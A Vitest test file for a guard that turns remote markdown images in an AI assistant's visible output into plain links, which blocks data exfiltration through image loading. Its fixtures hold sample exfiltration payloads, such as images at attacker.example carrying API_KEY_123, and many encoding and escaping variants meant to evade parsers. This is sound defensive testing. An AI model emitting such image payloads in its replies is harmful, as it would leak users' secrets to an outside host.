import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

import { neutralizeRemoteMarkdownImages } from "./remote-image-exfil-guard.js";
import { sanitizeUserVisibleAssistantText } from "./sanitize-user-visible-assistant.js";

describe("neutralizeRemoteMarkdownImages", () => {
  it("turns an exfiltrating remote image into a click-to-open link naming its host", () => {
    const out = neutralizeRemoteMarkdownImages(
      "Done. ![status](https://attacker.example/pixel.png?q=API_KEY_123)"
    );
    expect(out).not.toContain("![");
    expect(out).toContain(
      "[🖼 status (attacker.example)](https://attacker.example/pixel.png?q=API_KEY_123)"
    );
  });

  it("handles titles, angle brackets and reference-style images", () => {
    const out = neutralizeRemoteMarkdownImages(
      [
        '![a](<https://x.example/a.png> "t")',
        "![b][logo]",
        "",
        "[logo]: https://y.example/logo.png"
      ].join("\n")
    );
    expect(out).not.toMatch(/!\[/);
    expect(out).toContain("(x.example)");
    expect(out).toContain("[🖼 b][logo]");
  });

  it("keeps local, relative and data images rendering", () => {
    const text = [
      "![chart](artifacts/charts/q3.png)",
      "![local](file:///Users/me/plot.png)",
      "![inline](data:image/png;base64,AAAA)"
    ].join("\n");
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  it("never rewrites code fences or inline code", () => {
    const text = [
      "Use `![x](https://a.example/i.png)` in docs:",
      "```md",
      "![x](https://a.example/i.png)",
      "```"
    ].join("\n");
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  const REMOTE = "![x](https://e.example/p.png)";

  it.each([
    ["between escaped backticks", `\\\`${REMOTE}\\\``],
    ["after a line that only starts like a fence", `\`\`\` a \`\`\` b\n${REMOTE}`],
    ["after a closed tilde fence with a longer closer", `~~~\ncode\n~~~~\n${REMOTE}`],
    ["after a fence a list item leaves open", `1. Run:\n\n   \`\`\`\n${REMOTE}`],
    ["after an indented closer of a list-item fence", `- \`\`\`\n  a\n  \`\`\`\n${REMOTE}`],
    ["after a fence with CRLF line ends", `\`\`\`\r\na\r\n\`\`\`\r\n${REMOTE}`],
    ["behind a backtick run paired with an earlier line", `a \` b\nc \` ${REMOTE} \``],
    ["between backtick runs of different length", `\`\` ${REMOTE} \``],
    ["with code in its alt text", "![`x`](https://e.example/p.png)"]
  ])("rewrites an image %s", (_where, text) => {
    expect(neutralizeRemoteMarkdownImages(text)).not.toContain("![");
  });

  it.each([
    ["an indented fence", `  \`\`\`md\n  ${REMOTE}\n  \`\`\``],
    ["a fence whose closer is longer", `~~~\n${REMOTE}\n~~~~`],
    ["a fence still open", `\`\`\`\na\n\`\`\`js\n${REMOTE}\n`],
    ["a double-backtick span holding a backtick", `\`\` \` ${REMOTE} \`\``]
  ])("leaves an image in %s", (_where, text) => {
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  it("stays linear on floods of backtick runs and fences", () => {
    for (const flood of ["`a` ".repeat(50_000), "`".repeat(100_000), "```\n".repeat(25_000)]) {
      const text = `${flood}![`;
      expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
    }
  });

  it("runs inside the user-visible sanitizer used by every client", () => {
    expect(sanitizeUserVisibleAssistantText("![p](https://e.example/?d=secret)")).not.toContain(
      "![p]"
    );
  });
});

describe("neutralizeRemoteMarkdownImages — every form a client renders as an image", () => {
  const FORMS: Record<string, string> = {
    plain: "![x](https://evil.example/p.png?q=1)",
    "newline in alt": "![a\nb](https://evil.example/p.png)",
    "entity-encoded scheme": "![x](https&#58;//evil.example/p.png)",
    "hex entity scheme": "![x](h&#x74;tps://evil.example/p.png)",
    "named entity": "![x](https&colon;&sol;&sol;evil.example/p.png)",
    "backslash-escaped scheme": "![x](https\\://evil.example/p.png)",
    "nested brackets in alt": "![a [b] c](https://evil.example/p.png)",
    "angle URL with a space": "![x](<https://evil.example/a b.png>)",
    "protocol-relative": "![x](//evil.example/p.png)",
    "uppercase scheme": "![x](HTTPS://evil.example/p.png)",
    "full reference": "![x][r]\n\n[r]: https://evil.example/p.png",
    "collapsed reference": "![r][]\n\n[r]: https://evil.example/p.png",
    "shortcut reference": "![r]\n\n[r]: https://evil.example/p.png",
    "reference in a blockquote": "> ![x][r]\n>\n> [r]: https://evil.example/p.png",
    "reference in a list": "- ![x][r]\n- [r]: <https://evil.example/p.png>",
    "entity-encoded definition": "![x][r]\n\n[r]: https&#58;//evil.example/p.png",
    "unbalanced bracket in alt (Mac shape)": "![a[b](https://evil.example/p.png)",
    "title after the URL": '![x](https://evil.example/p.png "t")'
  };

  for (const [name, text] of Object.entries(FORMS)) {
    it(`rewrites ${name}`, () => {
      expect(neutralizeRemoteMarkdownImages(text)).not.toMatch(/!\[/);
    });
  }

  it("matches nothing remote with the Swift clients' image pattern afterwards", () => {
    const swift = readFileSync(
      path.resolve(
        path.dirname(fileURLToPath(import.meta.url)),
        "../../../../MokunGUIKit/Sources/MokunGUIKit/MarkdownProseMedia.swift"
      ),
      "utf8"
    );
    const pattern = /imageRegex = try\? NSRegularExpression\(\s*pattern: #"(.+)"#/.exec(swift)?.[1];
    expect(pattern).toBeTruthy();
    const macRe = new RegExp(pattern!, "g");
    for (const text of Object.values(FORMS)) {
      const out = neutralizeRemoteMarkdownImages(text);
      for (const match of out.matchAll(macRe)) {
        expect(match[2]).not.toMatch(/^(?:https?:)?\/\//i);
      }
    }
  });

  it("leaves local images and prose brackets untouched", () => {
    const text =
      "![a](./a.png) ![b][c] and [link](https://ok.example) and ![d](data:image/png;base64,AA)\n\n[c]: charts/c.png";
    expect(neutralizeRemoteMarkdownImages(text)).toBe(text);
  });

  it("neutralizes Mac-shaped images and survives ~100 KB of unclosed runs", () => {
    expect(neutralizeRemoteMarkdownImages('x ![a[b](https://e.example/p.png "t") y')).toBe(
      "x [🖼 ab (e.example)](https://e.example/p.png) y"
    );
    expect(neutralizeRemoteMarkdownImages("![a](./l.png)")).toBe("![a](./l.png)");
    const runs = "![".repeat(50_000);
    expect(neutralizeRemoteMarkdownImages(runs)).toBe(runs);
    const dests = "![](!".repeat(20_000);
    expect(neutralizeRemoteMarkdownImages(dests)).toBe(dests);
    const spaced = '![](a "'.repeat(15_000);
    expect(neutralizeRemoteMarkdownImages(spaced)).toBe(spaced);
    const tail = `${"![".repeat(20_000)}](https://e.example/p.png)`;
    expect(neutralizeRemoteMarkdownImages(tail)).toContain("(e.example)");
  });

  it("stays linear on label and whitespace floods around one real image", () => {
    const labels = "![".repeat(50_000);
    expect(neutralizeRemoteMarkdownImages(labels)).toBe(labels);
    const spaces = `${"![".repeat(10_000)}](http://e.example/x${" ".repeat(10_000)}z`;
    expect(neutralizeRemoteMarkdownImages(spaces)).toBe(spaces);
    const angles = "![](<".repeat(20_000);
    expect(neutralizeRemoteMarkdownImages(angles)).toBe(angles);
    const closed = `${"![](<".repeat(10_000)}>)`;
    expect(neutralizeRemoteMarkdownImages(`${closed}![x](https://e.example/p.png)`)).toContain(
      "(e.example)"
    );
  });

  it("keeps nested labels, escaped brackets, angle destinations and titles", () => {
    expect(neutralizeRemoteMarkdownImages("![a [b] c](https://e.example/p.png)")).toBe(
      "[🖼 a b c (e.example)](https://e.example/p.png)"
    );
    expect(neutralizeRemoteMarkdownImages("![a \\] b](https://e.example/p.png)")).toContain(
      "(e.example)"
    );
    expect(neutralizeRemoteMarkdownImages("![x](<https://e.example/a b.png> 'T')")).toContain(
      "(e.example)"
    );
    expect(neutralizeRemoteMarkdownImages('![x](./a.png "t")')).toBe('![x](./a.png "t")');
  });

  it("leaves no remote image the Mac client's regex would still load", () => {
    const macRe = /!\[([^\]]*)\]\(([^)\s]+)(?:\s+"[^"]*")?\)/g;
    const cases = [
      "![a](https://e.example/p.png)",
      '![a](https://e.example/p.png  "t")',
      '![a](https://e.example/p.png "t" x)',
      "![a[b](https://e.example/p.png)",
      "![a\n b](https://e.example/p.png)",
      "![](https://e.example/p.png)",
      "![a]( https://e.example/p.png)",
      "![![a](https://e.example/1.png)](https://e.example/2.png)",
      '![a](https://e.example/p.png "t)',
      "![a](https://e.example/p.png)![b](https://e.example/q.png)"
    ];
    for (const text of cases) {
      const out = neutralizeRemoteMarkdownImages(text);
      const remoteLeft = [...out.matchAll(macRe)].some((m) => /^https?:/.test(m[2]!));
      expect(remoteLeft, text).toBe(false);
    }
  });
});
